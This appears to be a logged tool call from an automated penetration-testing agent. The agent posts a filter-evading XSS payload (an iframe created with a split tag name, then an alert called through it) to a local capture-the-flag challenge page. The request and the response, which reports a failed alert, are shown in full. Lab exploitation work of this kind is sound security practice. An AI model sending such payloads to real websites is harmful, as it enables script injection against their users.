# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mp9InVPVlLL3sEy078bJwNy8AO
- **Identifier**: xss_dom_iframe_alert

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    solution: <script>var f=document.createElement('if'+'rame');f.src='about:blank';document.body.appendChild(f);setTimeout(function(){f.contentWindow.alert('XSS')},300)</script>
fuzztag: false
https: auto
keyword: flag
max-body-size: 6144
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 6fecfa26-4016-499e-8934-4e1e5603bc4a
timeout: 10
url: http://127.0.0.1:32809/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 1167,
  "duration_ms": 2160,
  "filter_reason": "",
  "filtered": false,
  "keyword": "flag",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32809/page
[info] request packet (484 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 239

solution=%3Cscript%3Evar+f%3Ddocument.createElement%28%27if%27%2B%27rame%27%29%3Bf.src%3D%27about%3Ablank%27%3Bdocument.body.appendChild%28f%29%3BsetTimeout%28function%28%29%7Bf.contentWindow.alert%28%27XSS%27%29%7D%2C300%29%3C%2Fscript%3E
[info] response: HTTP/1.0 200 OK (body size: 1167)
[info] response packet (1323 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:02:51 GMT
Content-Length: 1167


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    varf=document.createElement('if'+'rame');f.src='about:blank';document.body.appendChild(f);setTimeout(function(){f.contentWindow.alert('XSS')},300)
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [solution]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.
[info] searching keyword pattern: flag
[info] keyword match: not found in response (1323 bytes). The HTTP response is still shown above; verify keyword spelling/case or retry without keyword to inspect the normal response preview.


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/12_session_20261130_6fecf/task_react-http12700132809the_main_goal_i-3Mp7FUNh/tool_calls/55_do_http_request_xss_dom_iframe_alert/manifest.json)
